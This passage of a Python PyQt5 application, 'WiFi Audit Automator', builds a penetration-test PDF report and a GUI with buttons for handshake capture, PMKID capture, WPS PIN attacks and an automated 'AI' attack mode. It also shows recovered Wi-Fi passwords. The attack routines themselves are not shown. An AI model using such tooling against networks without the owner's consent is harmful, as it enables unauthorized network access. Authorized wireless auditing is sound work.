        &nbsp;&nbsp;• PMKID Capture (RSNE-based, no deauth required)<br/>
        &nbsp;&nbsp;• WPS PIN Attack (Pixie Dust / brute force)<br/>
        <br/>
        <b>Phase 4: Cracking</b> — Dictionary-based cracking of captured handshakes 
        and PMKID hashes using aircrack-ng and hashcat.
        <br/><br/>
        <b>Phase 5: Reporting</b> — Documentation of findings, risk assessment, 
        and remediation recommendations.
        """
        story.append(Paragraph(methodology_text, normal_style))
        story.append(PageBreak())

        # ── Findings ────────────────────────────────────────────────────
        story.append(Paragraph("3. Detailed Findings", heading_style))
        story.append(HRFlowable(width="100%", thickness=1, color=HexColor('#16213e')))
        story.append(Spacer(1, 0.3*cm))

        # Summary statistics
        story.append(Paragraph("3.1 Network Statistics", subheading_style))
        stats_data = [
            ["Metric", "Value"],
            ["Total Networks Found", str(total)],
            ["WPA3 Networks", str(wpa3)],
            ["WPA2/WPA Networks", str(total - wpa3 - wep)],
            ["WEP Networks (Deprecated)", str(wep)],
            ["Networks with WPS Enabled", str(sum(1 for ap in aps if ap.wps))],
            ["Networks Cracked", str(cracked)],
            ["Average Signal Strength", f"{sum(ap.signal for ap in aps)/total:.0f} dBm" if total > 0 else "N/A"],
        ]
        t = Table(stats_data, colWidths=[6*cm, 6*cm])
        t.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (-1, 0), HexColor('#0f3460')),
            ('TEXTCOLOR', (0, 0), (-1, 0), white),
            ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
            ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
            ('FONTSIZE', (0, 0), (-1, -1), 10),
            ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
            ('GRID', (0, 0), (-1, -1), 0.5, HexColor('#cccccc')),
            ('ROWBACKGROUNDS', (0, 1), (-1, -1), [white, HexColor('#f8f9fa')]),
        ]))
        story.append(t)
        story.append(Spacer(1, 0.5*cm))

        # ── Individual AP Findings ──────────────────────────────────────
        story.append(Paragraph("3.2 Access Point Details", subheading_style))
        story.append(Spacer(1, 0.2*cm))

        for i, ap in enumerate(aps, 1):
            risk = ap.risk_level()
            risk_color = {
                RiskLevel.CRITICAL: '#e94560',
                RiskLevel.HIGH: '#ff6b35',
                RiskLevel.MEDIUM: '#ffc107',
                RiskLevel.LOW: '#28a745',
                RiskLevel.INFO: '#17a2b8'
            }[risk]

            story.append(Paragraph(
                f"<font color='{risk_color}'><b>#{i}: {ap.ssid}</b></font>"
                f" — <font color='{risk_color}'>{risk.value}</font>",
                subheading_style
            ))

            details = [
                ["Property", "Value"],
                ["BSSID", ap.bssid],
                ["SSID", ap.ssid],
                ["Channel", str(ap.channel)],
                ["Signal Strength", f"{ap.signal} dBm"],
                ["Encryption", ap.encryption],
                ["WPS Enabled", "Yes" if ap.wps else "No"],
                ["Clients", str(len(ap.clients))],
                ["Risk Level", risk.value],
            ]

            if ap.recommended_attack:
                details.append(["Recommended Attack", ap.recommended_attack])
            if ap.success_probability > 0:
                details.append(["Attack Success Probability", f"{ap.success_probability*100:.0f}%"])
            if ap.password:
                details.append(["<font color='#e94560'><b>Password</b></font>",
                               f"<font color='#e94560'><b>{ap.password}</b></font>"])

            t = Table(details, colWidths=[5*cm, 7*cm])
            t.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, 0), HexColor(risk_color)),
                ('TEXTCOLOR', (0, 0), (-1, 0), white),
                ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
                ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
                ('FONTSIZE', (0, 0), (-1, -1), 9),
                ('BOTTOMPADDING', (0, 0), (-1, 0), 10),
                ('GRID', (0, 0), (-1, -1), 0.5, HexColor('#cccccc')),
                ('ROWBACKGROUNDS', (0, 1), (-1, -1), [white, HexColor('#f8f9fa')]),
            ]))
            story.append(t)
            story.append(Spacer(1, 0.3*cm))

        story.append(PageBreak())

        # ── Recommendations ─────────────────────────────────────────────
        story.append(Paragraph("4. Security Recommendations", heading_style))
        story.append(HRFlowable(width="100%", thickness=1, color=HexColor('#16213e')))
        story.append(Spacer(1, 0.3*cm))

        recommendations = []

        if wep > 0:
            recommendations.append(
                "<b>Critical:</b> Replace all WEP-encrypted networks immediately. "
                "WEP is deprecated and can be cracked in minutes. Upgrade to WPA2 or WPA3."
            )

        wps_count = sum(1 for ap in aps if ap.wps)
        if wps_count > 0:
            recommendations.append(
                f"<b>High:</b> Disable WPS on {wps_count} network(s). "
                "WPS PIN brute-force attacks can recover the network password in hours."
            )

        if cracked > 0:
            recommendations.append(
                f"<b>Critical:</b> {cracked} network password(s) were recovered from "
                "dictionary attack. Enforce strong passphrases (12+ characters, "
                "mix of uppercase, lowercase, digits, and symbols)."
            )

        recommendations.extend([
            "<b>Medium:</b> Enable WPA3 if supported by hardware. "
            "WPA3 provides stronger encryption and protection against dictionary attacks.",

            "<b>Medium:</b> Disable SSID broadcast hiding if enabled — "
            "it provides no real security and can cause compatibility issues.",

            "<b>Low:</b> Implement rogue AP detection to identify evil twin attacks. "
            "Monitor for unexpected access points with the same SSID.",

            "<b>Info:</b> Regularly audit wireless networks and update firmware "
            "on all access points to patch known vulnerabilities."
        ])

        for rec in recommendations:
            story.append(Paragraph(f"• {rec}", normal_style))
            story.append(Spacer(1, 0.2*cm))

        story.append(Spacer(1, 1*cm))

        # ── Disclaimer ──────────────────────────────────────────────────
        story.append(Paragraph("5. Disclaimer", heading_style))
        story.append(HRFlowable(width="100%", thickness=1, color=HexColor('#16213e')))
        story.append(Spacer(1, 0.3*cm))
        story.append(Paragraph(
            "This assessment was conducted as an authorized penetration test with "
            "explicit permission from the network owner. The findings represent a "
            "point-in-time assessment and may not reflect ongoing security posture. "
            "Regular security assessments are recommended to maintain optimal security.",
            normal_style
        ))

        # Build PDF
        doc.build(story)
        return output_path


# ═══════════════════════════════════════════════════════════════════════════════
# ║
# ║  GUI APPLICATION
# ═══════════════════════════════════════════════════════════════════════════════

class WiFiAuditGUI(QMainWindow):
    """Main GUI Application Window."""

    def __init__(self):
        super().__init__()
        self.aps: List[AccessPoint] = []
        self.scan_worker = None
        self.attack_worker = None
        self.selected_ap: Optional[AccessPoint] = None
        self.monitor_interface = None
        self.wordlist_path = None
        self.interface_name = None
        self.attack_history = []
        self.current_results = {}

        self.init_ui()
        self.refresh_interfaces()
        self.statusBar().showMessage("Ready. Select interface and scan.")

    def init_ui(self):
        """Initialize the user interface."""
        self.setWindowTitle("WiFi Audit Automator v2.0 — Professional Edition")
        self.setGeometry(100, 50, 1400, 900)
        self.setMinimumSize(1100, 700)

        # Apply dark theme styling
        self.setStyleSheet("""
            QMainWindow {
                background-color: #0f1115;
            }
            QWidget {
                background-color: #0f1115;
                color: #e8edf2;
                font-family: 'Segoe UI', 'Ubuntu', 'Arial', sans-serif;
            }
            QGroupBox {
                font-size: 13px;
                font-weight: bold;
                border: 1px solid #2e3846;
                border-radius: 8px;
                margin-top: 12px;
                padding: 15px 10px 10px 10px;
                background-color: #171b22;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                subcontrol-position: top left;
                padding: 4px 12px;
                background-color: #202631;
                border-radius: 4px;
                color: #5eead4;
            }
            QPushButton {
                background-color: #202631;
                color: #e8edf2;
                border: none;
                border-radius: 6px;
                padding: 8px 18px;
                font-size: 12px;
                font-weight: bold;
                min-height: 30px;
            }
            QPushButton:hover {
                background-color: #293241;
                border: 1px solid #2dd4bf;
            }
            QPushButton:pressed {
                background-color: #111827;
            }
            QPushButton:disabled {
                background-color: #242832;
                color: #6b7280;
            }
            QPushButton#dangerBtn {
                background-color: #ef4444;
            }
            QPushButton#dangerBtn:hover {
                background-color: #f87171;
            }
            QPushButton#successBtn {
                background-color: #0f9f8f;
            }
            QPushButton#successBtn:hover {
                background-color: #14b8a6;
            }
            QTableWidget {
                background-color: #171b22;
                alternate-background-color: #1d2430;
                gridline-color: #2e3846;
                border: 1px solid #2e3846;
                border-radius: 6px;
                font-size: 11px;
                selection-background-color: #0f766e;
                selection-color: #ffffff;
            }
            QTableWidget::item {
                padding: 6px;
            }
            QHeaderView::section {
                background-color: #202631;
                color: #5eead4;
                font-weight: bold;
                padding: 8px;
                border: 1px solid #0f1115;
                font-size: 11px;
            }
            QTextEdit, QPlainTextEdit {
                background-color: #0b0f14;
                color: #cbd5e1;
                border: 1px solid #2e3846;
                border-radius: 6px;
                font-family: 'Courier New', monospace;
                font-size: 11px;
                padding: 8px;
            }
            QComboBox {
                background-color: #171b22;
                color: #e8edf2;
                border: 1px solid #2e3846;
                border-radius: 6px;
                padding: 6px 12px;
                font-size: 12px;
                min-height: 28px;
            }
            QComboBox::drop-down {
                border: none;
            }
            QComboBox QAbstractItemView {
                background-color: #171b22;
                color: #e8edf2;
                selection-background-color: #0f766e;
            }
            QSpinBox, QLineEdit {
                background-color: #171b22;
                color: #e8edf2;
                border: 1px solid #2e3846;
                border-radius: 6px;
                padding: 6px;
                font-size: 12px;
                min-height: 24px;
            }
            QCheckBox {
                spacing: 8px;
                font-size: 12px;
            }
            QCheckBox::indicator {
                width: 18px;
                height: 18px;
                border-radius: 3px;
                border: 1px solid #2e3846;
                background-color: #171b22;
            }
            QCheckBox::indicator:checked {
                background-color: #2dd4bf;
                border: 1px solid #2dd4bf;
            }
            QProgressBar {
                border: 1px solid #2e3846;
                border-radius: 6px;
                text-align: center;
                font-size: 11px;
                color: white;
                background-color: #171b22;
                height: 22px;
            }
            QProgressBar::chunk {
                background-color: #2dd4bf;
                border-radius: 5px;
            }
            QTabWidget::pane {
                border: 1px solid #2e3846;
                border-radius: 6px;
                background-color: #0f1115;
            }
            QTabBar::tab {
                background-color: #171b22;
                color: #9aa4b2;
                padding: 10px 22px;
                font-size: 12px;
                font-weight: bold;
                border: 1px solid #2e3846;
                border-bottom: none;
                border-top-left-radius: 6px;
                border-top-right-radius: 6px;
                margin-right: 2px;
            }
            QTabBar::tab:selected {
                background-color: #0f1115;
                color: #5eead4;
                border-bottom: 2px solid #2dd4bf;
            }
            QTabBar::tab:hover {
                color: #e8edf2;
            }
            QLabel {
                font-size: 12px;
            }
            QLabel#titleLabel {
                font-size: 22px;
                font-weight: bold;
                color: #5eead4;
                padding: 10px;
            }
            QLabel#subtitleLabel {
                font-size: 13px;
                color: #9aa4b2;
                padding: 0px 10px 10px 10px;
            }
            QLabel#statsLabel {
                font-size: 24px;
                font-weight: bold;
                color: #5eead4;
            }
            QLabel#statsDesc {
                font-size: 11px;
                color: #9aa4b2;
            }
            QFrame {
                border: 1px solid #2e3846;
                border-radius: 8px;
            }
            QFrame#statCard {
                background-color: #171b22;
                border: 1px solid #2e3846;
                border-radius: 8px;
                padding: 10px;
            }
            QSlider::groove:horizontal {
                height: 6px;
                background: #171b22;
                border-radius: 3px;
            }
            QSlider::handle:horizontal {
                background: #2dd4bf;
                border-radius: 8px;
                width: 16px;
                height: 16px;
                margin: -5px 0;
            }
            QSlider::sub-page:horizontal {
                background: #2dd4bf;
                border-radius: 3px;
            }
        """)

        # ─── Central Widget ────────────────────────────────────────────
        central = QWidget()
        self.setCentralWidget(central)
        main_layout = QVBoxLayout(central)
        main_layout.setSpacing(10)
        main_layout.setContentsMargins(15, 10, 15, 10)

        # ─── Header ─────────────────────────────────────────────────────
        header = QWidget()
        header.setStyleSheet(
            "background-color: #171b22; border: 1px solid #2e3846; "
            "border-radius: 10px; padding: 5px;"
        )
        header_layout = QHBoxLayout(header)

        title_widget = QWidget()
        title_layout = QVBoxLayout(title_widget)
        title_layout.setSpacing(2)
        title = QLabel("🔐 WiFi Audit Automator")
        title.setObjectName("titleLabel")
        subtitle = QLabel("Professional Wireless Security Assessment Suite — AI-Powered")
        subtitle.setObjectName("subtitleLabel")
        title_layout.addWidget(title)
        title_layout.addWidget(subtitle)

        header_layout.addWidget(title_widget)
        header_layout.addStretch()

        # Status indicator
        self.status_indicator = QLabel("●")
        self.status_indicator.setStyleSheet("""
            font-size: 28px; color: #6b7280; padding: 5px 15px;
        """)
        self.status_label = QLabel("INACTIVE")
        self.status_label.setStyleSheet("""
            font-size: 13px; font-weight: bold; color: #6b7280; padding: 5px;
        """)
        status_widget = QWidget()
        status_layout = QHBoxLayout(status_widget)
        status_layout.addWidget(self.status_indicator)
        status_layout.addWidget(self.status_label)
        header_layout.addWidget(status_widget)

        main_layout.addWidget(header)

        # ─── Top Controls ──────────────────────────────────────────────
        controls = QWidget()
        controls_layout = QHBoxLayout(controls)
        controls_layout.setSpacing(10)

        # Interface selection
        controls_layout.addWidget(QLabel("Interface:"))
        self.interface_combo = QComboBox()
        self.interface_combo.setMinimumWidth(160)
        self.interface_combo.setToolTip("Select wlan0mon if it is already in monitor mode.")
        controls_layout.addWidget(self.interface_combo)

        self.refresh_iface_btn = QPushButton("🔄")
        self.refresh_iface_btn.setMaximumWidth(36)
        self.refresh_iface_btn.setToolTip("Refresh wireless interfaces")
        self.refresh_iface_btn.clicked.connect(self.refresh_interfaces)
        controls_layout.addWidget(self.refresh_iface_btn)

        # Wordlist selection
        controls_layout.addWidget(QLabel("Wordlist:"))
        self.wordlist_btn = QPushButton("Browse...")
        self.wordlist_btn.clicked.connect(self.select_wordlist)
        self.wordlist_btn.setStyleSheet("background-color: #16a34a;")
        controls_layout.addWidget(self.wordlist_btn)

        self.wordlist_label = QLabel("None selected")
        self.wordlist_label.setStyleSheet("color: #9aa4b2; font-size: 11px;")
        controls_layout.addWidget(self.wordlist_label)

        controls_layout.addStretch()

        main_layout.addWidget(controls)

        # ─── Main Content ──────────────────────────────────────────────
        content = QSplitter(Qt.Horizontal)

        # Left Panel - Scan Results
        left_panel = QWidget()
        left_layout = QVBoxLayout(left_panel)
        left_layout.setSpacing(8)

        # Scan controls
        scan_controls = QHBoxLayout()
        self.scan_btn = QPushButton("📡 SCAN NETWORKS")
        self.scan_btn.setObjectName("successBtn")
        self.scan_btn.setMinimumHeight(40)
        self.scan_btn.setToolTip("Scan nearby WiFi access points with airodump-ng")
        self.scan_btn.setStyleSheet("""
            QPushButton {
                background-color: #0f9f8f;
                color: white;
                font-size: 14px;
                font-weight: bold;
                border-radius: 8px;
                padding: 10px 20px;
            }
            QPushButton:hover {
                background-color: #14b8a6;
            }
            QPushButton:pressed {
                background-color: #0f766e;
            }
            QPushButton:disabled {
                background-color: #242832;
                color: #6b7280;
            }
        """)
        self.scan_btn.clicked.connect(self.start_scan)
        scan_controls.addWidget(self.scan_btn)

        self.stop_btn = QPushButton("⏹ STOP")
        self.stop_btn.setObjectName("dangerBtn")
        self.stop_btn.setMinimumHeight(40)
        self.stop_btn.clicked.connect(self.stop_operations)
        self.stop_btn.setEnabled(False)
        scan_controls.addWidget(self.stop_btn)

        left_layout.addLayout(scan_controls)

        # AP Table
        self.ap_table = QTableWidget()
        self.ap_table.setColumnCount(8)
        self.ap_table.setHorizontalHeaderLabels([
            "#", "SSID", "BSSID", "Ch", "Signal", "Encryption", "WPS", "Risk"
        ])
        self.ap_table.setAlternatingRowColors(True)
        self.ap_table.setSelectionBehavior(QTableWidget.SelectRows)
        self.ap_table.setSelectionMode(QTableWidget.SingleSelection)
        self.ap_table.setEditTriggers(QTableWidget.NoEditTriggers)
        self.ap_table.setSortingEnabled(True)
        self.ap_table.itemSelectionChanged.connect(self.on_ap_selected)
        header = self.ap_table.horizontalHeader()
        header.setSectionResizeMode(1, QHeaderView.Stretch)
        header.setSectionResizeMode(2, QHeaderView.ResizeToContents)
        left_layout.addWidget(self.ap_table)

        # Stats bar
        stats_bar = QWidget()
        stats_layout = QHBoxLayout(stats_bar)
        stats_layout.setSpacing(15)
        self.stats_total = QLabel("Found: 0")
        self.stats_total.setStyleSheet("font-size: 12px; color: #9aa4b2; font-weight: bold;")
        self.stats_critical = QLabel("Critical: 0")
        self.stats_critical.setStyleSheet("font-size: 12px; color: #f43f5e; font-weight: bold;")
        self.stats_high = QLabel("High: 0")
        self.stats_high.setStyleSheet("font-size: 12px; color: #f97316; font-weight: bold;")
        self.stats_cracked = QLabel("Cracked: 0")
        self.stats_cracked.setStyleSheet("font-size: 12px; color: #22c55e; font-weight: bold;")
        stats_layout.addWidget(self.stats_total)
        stats_layout.addWidget(self.stats_critical)
        stats_layout.addWidget(self.stats_high)
        stats_layout.addStretch()
        stats_layout.addWidget(self.stats_cracked)
        left_layout.addWidget(stats_bar)

        content.addWidget(left_panel)

        # Right Panel - Details + Attack
        right_panel = QWidget()
        right_layout = QVBoxLayout(right_panel)
        right_layout.setSpacing(8)

        # Tab widget
        self.tabs = QTabWidget()
        right_layout.addWidget(self.tabs)

        # ── Tab 1: Target Info ──────────────────────────────────────────
        info_tab = QWidget()
        info_layout = QVBoxLayout(info_tab)

        # AI Recommendation Box
        ai_group = QGroupBox("🧠 AI Attack Recommendation Engine")
        ai_layout = QVBoxLayout(ai_group)

        self.ai_recommendation = QLabel("Select a target network to see AI-powered attack recommendations")
        self.ai_recommendation.setStyleSheet("""
            font-size: 13px; color: #aeb8c5; padding: 15px;
            background-color: #0b0f14; border: 1px solid #2e3846; border-radius: 6px;
        """)
        self.ai_recommendation.setWordWrap(True)
        self.ai_recommendation.setMinimumHeight(100)
        ai_layout.addWidget(self.ai_recommendation)

        # Probability bar
        prob_layout = QHBoxLayout()
        prob_layout.addWidget(QLabel("Success Probability:"))
        self.prob_bar = QProgressBar()
        self.prob_bar.setMaximum(100)
        self.prob_bar.setValue(0)
        prob_layout.addWidget(self.prob_bar)
        self.prob_label = QLabel("0%")
        self.prob_label.setMinimumWidth(40)
        prob_layout.addWidget(self.prob_label)
        ai_layout.addLayout(prob_layout)

        info_layout.addWidget(ai_group)

        # AP Details
        details_group = QGroupBox("📋 Target Details")
        details_layout = QGridLayout(details_group)
        details_layout.setSpacing(8)

        labels = [
            ("SSID:", "detail_ssid"), ("BSSID:", "detail_bssid"),
            ("Channel:", "detail_ch"), ("Signal:", "detail_signal"),
            ("Encryption:", "detail_enc"), ("WPS:", "detail_wps"),
            ("Clients:", "detail_clients"), ("Risk Level:", "detail_risk"),
        ]
        self.detail_labels = {}
        for i, (text, name) in enumerate(labels):
            row, col = divmod(i, 2)
            lbl = QLabel(text)
            lbl.setStyleSheet("font-weight: bold; color: #9aa4b2;")
            details_layout.addWidget(lbl, row, col*2)
            val = QLabel("—")
            val.setObjectName(name)
            self.detail_labels[name] = val
            details_layout.addWidget(val, row, col*2+1)

        info_layout.addWidget(details_group)

        # Attack buttons
        attack_btn_group = QGroupBox("⚡ Launch Attack")
        attack_btn_layout = QHBoxLayout(attack_btn_group)

        self.attack_auto_btn = QPushButton("🤖 AI AUTO ATTACK")
        self.attack_auto_btn.setObjectName("successBtn")
        self.attack_auto_btn.setMinimumHeight(40)
        self.attack_auto_btn.clicked.connect(lambda: self.start_attack("auto"))
        self.attack_auto_btn.setEnabled(False)

        self.attack_hs_btn = QPushButton("📶 Handshake")
        self.attack_hs_btn.clicked.connect(lambda: self.start_attack("4-Way Handshake Capture"))
        self.attack_hs_btn.setEnabled(False)

        self.attack_pmkid_btn = QPushButton("🔑 PMKID")
        self.attack_pmkid_btn.clicked.connect(lambda: self.start_attack("PMKID Capture"))
        self.attack_pmkid_btn.setEnabled(False)

        self.attack_wps_btn = QPushButton("🔐 WPS PIN")
        self.attack_wps_btn.clicked.connect(lambda: self.start_attack("WPS PIN Attack"))
        self.attack_wps_btn.setEnabled(False)

        attack_btn_layout.addWidget(self.attack_auto_btn)
        attack_btn_layout.addWidget(self.attack_hs_btn)
        attack_btn_layout.addWidget(self.attack_pmkid_btn)
        attack_btn_layout.addWidget(self.attack_wps_btn)

        info_layout.addWidget(attack_btn_group)
        info_layout.addStretch()
        self.tabs.addTab(info_tab, "🎯 Target Info")

        # ── Tab 2: Live Log ─────────────────────────────────────────────
        log_tab = QWidget()
        log_layout = QVBoxLayout(log_tab)

        self.log_output = QTextEdit()
        self.log_output.setReadOnly(True)
        self.log_output.setStyleSheet("""
            background-color: #0b0f14;
            color: #cbd5e1;
            font-family: 'Courier New', monospace;
            font-size: 11px;
            border: 1px solid #2e3846;
            border-radius: 6px;
        """)
        log_layout.addWidget(self.log_output)

        log_controls = QHBoxLayout()
        clear_log_btn = QPushButton("🗑 Clear Log")
        clear_log_btn.clicked.connect(self.log_output.clear)
        log_controls.addWidget(clear_log_btn)
        log_controls.addStretch()
        log_layout.addLayout(log_controls)

        self.tabs.addTab(log_tab, "📜 Live Log")

        # ── Tab 3: Attack Results ───────────────────────────────────────
        results_tab = QWidget()
        results_layout = QVBoxLayout(results_tab)

        self.results_text = QTextEdit()
        self.results_text.setReadOnly(True)
        results_layout.addWidget(self.results_text)

        self.tabs.addTab(results_tab, "📊 Results")

        # ── Tab 4: Reports ──────────────────────────────────────────────
        report_tab = QWidget()
        report_layout = QVBoxLayout(report_tab)

        report_instructions = QLabel(
            "Generate professional PDF penetration testing reports for clients "
            "and stakeholders. Reports include executive summary, risk ratings, "
            "detailed findings, and remediation recommendations."
        )
        report_instructions.setWordWrap(True)
        report_instructions.setStyleSheet("padding: 10px; font-size: 12px; color: #9aa4b2;")
        report_layout.addWidget(report_instructions)

        report_btn_layout = QHBoxLayout()

        self.generate_pdf_btn = QPushButton("📄 Generate PDF Report")
        self.generate_pdf_btn.setObjectName("successBtn")
        self.generate_pdf_btn.setMinimumHeight(40)
        self.generate_pdf_btn.clicked.connect(self.generate_report)
        self.generate_pdf_btn.setEnabled(False)
        report_btn_layout.addWidget(self.generate_pdf_btn)

        self.generate_html_btn = QPushButton("🌐 Generate HTML Report")
        self.generate_html_btn.setMinimumHeight(40)
        self.generate_html_btn.clicked.connect(self.generate_html_report)
        report_btn_layout.addWidget(self.generate_html_btn)

        report_layout.addLayout(report_btn_layout)
        report_layout.addStretch()

        self.tabs.addTab(report_tab, "📑 Reports")

        content.addWidget(right_panel)
        content.setSizes([700, 700])
        main_layout.addWidget(content)

        # ─── Menu Bar ───────────────────────────────────────────────────
        menubar = self.menuBar()
        menubar.setStyleSheet("""
            QMenuBar { background-color: #171b22; color: #e8edf2; padding: 2px; }
            QMenuBar::item:selected { background-color: #0f766e; }
            QMenu { background-color: #171b22; color: #e8edf2; border: 1px solid #2e3846; }
            QMenu::item:selected { background-color: #0f766e; }
        """)

        file_menu = menubar.addMenu("&File")
        export_action = QAction("Export Results (JSON)", self)
        export_action.triggered.connect(self.export_results)
        file_menu.addAction(export_action)

        load_action = QAction("Load Previous Scan", self)
        load_action.triggered.connect(self.load_scan)
        file_menu.addAction(load_action)

        file_menu.addSeparator()
        exit_action = QAction("Exit", self)
        exit_action.triggered.connect(self.close)
        file_menu.addAction(exit_action)

        tools_menu = menubar.addMenu("&Tools")
        deps_action = QAction("Check Dependencies", self)
        deps_action.triggered.connect(self.check_deps)
        tools_menu.addAction(deps_action)

        help_menu = menubar.addMenu("&Help")
        about_action = QAction("About", self)
        about_action.triggered.connect(self.show_about)
        help_menu.addAction(about_action)

        # Status bar
        self.statusBar().setStyleSheet("""
            background-color: #171b22; color: #9aa4b2; padding: 4px;
            font-size: 11px;
        """)

        # ─── Log initial message ────────────────────────────────────────
        self.log("═" * 60)
        self.log("WiFi Audit Automator v2.0 — Professional Edition")
        self.log(f"Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        self.log("═" * 60)
        self.log("")

    # ─── Interface Methods ──────────────────────────────────────────────────

    def refresh_interfaces(self):
        """Refresh the list of wireless interfaces."""
        self.interface_combo.clear()
        ifaces = get_physical_interfaces()
        if ifaces:
            ifaces = sorted(set(ifaces), key=lambda iface: (not is_monitor_interface(iface), iface))
            self.interface_combo.addItems(ifaces)
            self.interface_combo.setCurrentIndex(0)
        else:
            self.interface_combo.addItem("No wireless interfaces found")
        self.log(f"Found interfaces: {ifaces}")

    def select_wordlist(self):
        """Open file dialog to select wordlist."""
        path, _ = QFileDialog.getOpenFileName(
            self, "Select Wordlist", "/usr/share/wordlists/",
            "Wordlists (*.txt *.lst);;All Files (*)"
        )
        if path:
            self.wordlist_path = path
            self.wordlist_label.setText(os.path.basename(path))
            self.wordlist_label.setStyleSheet("color: #22c55e; font-size: 11px;")
            self.log(f"Wordlist selected: {path}")

    def check_deps(self):
        """Check and display missing dependencies."""
        deps = [
            "aircrack-ng", "airodump-ng", "aireplay-ng", "airmon-ng",
            "iwconfig", "hcxdumptool", "hcxpcapngtool", "hashcat"
        ]
        missing = check_dependencies(deps)

        if missing:
            msg = f"Missing tools: {', '.join(missing)}\n\nInstall with:\nsudo apt install {' '.join(missing)}"
            QMessageBox.warning(self, "Missing Dependencies", msg)
            self.log(f"Missing dependencies: {missing}", "WARN")
        else:
            QMessageBox.information(self, "Dependencies", "All dependencies satisfied ✓")
            self.log("All dependencies OK")

    def show_about(self):
        QMessageBox.about(self, "About WiFi Audit Automator v2.0",
            "WiFi Audit Automator v2.0 — Professional Edition\n\n"
            "Authorized Penetration Testing Tool\n\n"
            "Features:\n"
            "✓ PyQt5 GUI Dashboard\n"
            "✓ AI-Powered Attack Recommendations\n"
            "✓ Success Probability Estimation\n"
            "✓ Professional PDF Report Generation\n"
            "✓ Real-time Scan Visualization\n\n"
            "For authorized security assessments only."
        )

    def export_results(self):
        """Export scan results as JSON."""
        if not self.aps:
            QMessageBox.warning(self, "No Data", "No scan results to export.")
            return

        path, _ = QFileDialog.getSaveFileName(
            self, "Export Results", f"wifi_audit_results_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json",
            "JSON Files (*.json)"
        )
        if path:
            data = {
                "timestamp": datetime.now().isoformat(),
                "total_aps": len(self.aps),
                "access_points": [asdict(ap) for ap in self.aps],
                "cracked": {ap.bssid: ap.password for ap in self.aps if ap.password}
            }
            with open(path, "w") as f:
                json.dump(data, f, indent=2)
            self.log(f"Results exported: {path}")

    def load_scan(self):
        """Load previous scan results."""
        path, _ = QFileDialog.getOpenFileName(
            self, "Load Scan Results", "", "JSON Files (*.json)"
        )
        if path:
            try:
                with open(path, "r") as f:
                    data = json.load(f)
                self.aps = [AccessPoint(**ap) for ap in data["access_points"]]
                self.refresh_table()
                self.update_stats()
                self.log(f"Loaded {len(self.aps)} APs from {path}")
            except Exception as e:
                QMessageBox.critical(self, "Error", f"Failed to load: {str(e)}")

    def log(self, message: str, level: str = "INFO"):
        """Add message to the live log tab."""
        timestamp = datetime.now().strftime("%H:%M:%S")
        colors = {
            "INFO": "#cbd5e1",
            "WARN": "#f59e0b",
            "ERROR": "#f43f5e",
            "SUCCESS": "#22c55e",
            "AI": "#2dd4bf"
        }
        color = colors.get(level, "#cbd5e1")
        icon = {"INFO": "ℹ", "WARN": "⚠", "ERROR": "✗", "SUCCESS": "✓", "AI": "🧠"}.get(level, " ")

        formatted = f'<span style="color: #6b7280;">[{timestamp}]</span> ' \
                    f'<span style="color: {color};">{icon} [{level}] {message}</span><br>'
        self.log_output.insertHtml(formatted)
        # Auto-scroll
        cursor = self.log_output.textCursor()
        cursor.movePosition(QTextCursor.End)
        self.log_output.setTextCursor(cursor)

    def set_status(self, status: str, color: str = "#6b7280"):
        """Update the status indicator."""
        self.status_indicator.setStyleSheet(f"font-size: 28px; color: {color}; padding: 5px 15px;")
        self.status_label.setText(status)
        self.status_label.setStyleSheet(f"font-size: 13px; font-weight: bold; color: {color}; padding: 5px;")

    # ─── Scan Operations ────────────────────────────────────────────────────

    def start_scan(self):
        """Start WiFi network scan."""
        iface = self.interface_combo.currentText()
        if not iface or "No wireless" in iface:
            QMessageBox.warning(self, "No Interface", "No wireless interface available.")
            return

        self.interface_name = iface
        scan_time = DEFAULT_SCAN_SECONDS

        self.aps = []
        self.refresh_table()
        self.scan_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)
        self.set_status("SCANNING", "#f59e0b")

        self.log(f"Starting scan on {iface}...")
        self.scan_worker = ScanWorker(iface, scan_time)
        self.scan_worker.progress.connect(lambda msg: self.set_status(msg, "#f59e0b"))
        self.scan_worker.finished.connect(self.on_scan_finished)
        self.scan_worker.error.connect(self.on_scan_error)
        self.scan_worker.start()

    def on_scan_finished(self, aps: List[AccessPoint]):
        """Handle scan completion."""
        self.aps = aps
        self.refresh_table()
        self.update_stats()
        self.scan_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)

        if not aps:
            self.set_status("NO NETWORKS FOUND", "#f43f5e")
            self.log("No networks found. Check monitor mode, permissions, rfkill, and adapter channel support.", "WARN")
            return

        self.set_status(f"FOUND {len(aps)} NETWORKS", "#22c55e")
        self.log(f"Scan complete. Found {len(aps)} networks.", "SUCCESS")
        self.generate_pdf_btn.setEnabled(True)

        # Run AI analysis on all APs
        self._analyze_all_aps()

        # Auto-select strongest
        self.ap_table.selectRow(0)

    def on_scan_error(self, error_msg: str):
        """Handle scan error."""
        self.scan_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        self.set_status("ERROR", "#f43f5e")
        self.log(f"Scan error: {error_msg}", "ERROR")
        QMessageBox.critical(self, "Scan Error", error_msg)

    def stop_operations(self):
        """Stop any running operations."""
        if self.scan_worker and self.scan_worker.isRunning():
            self.scan_worker.stop()
            self.scan_worker.wait()
            self.log("Scan stopped by user", "WARN")

        if self.attack_worker and self.attack_worker.isRunning():
            self.attack_worker.stop()
            self.attack_worker.wait()
            self.log("Attack stopped by user", "WARN")

        self.scan_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        self.set_status("STOPPED", "#f59e0b")

    # ─── Table Management ───────────────────────────────────────────────────

    def refresh_table(self):
        """Refresh the access point table."""
        self.ap_table.setRowCount(len(self.aps))
        for i, ap in enumerate(self.aps):
            risk = ap.risk_level()
            risk_color = {
                RiskLevel.CRITICAL: "#f43f5e",
                RiskLevel.HIGH: "#f97316",
                RiskLevel.MEDIUM: "#f59e0b",
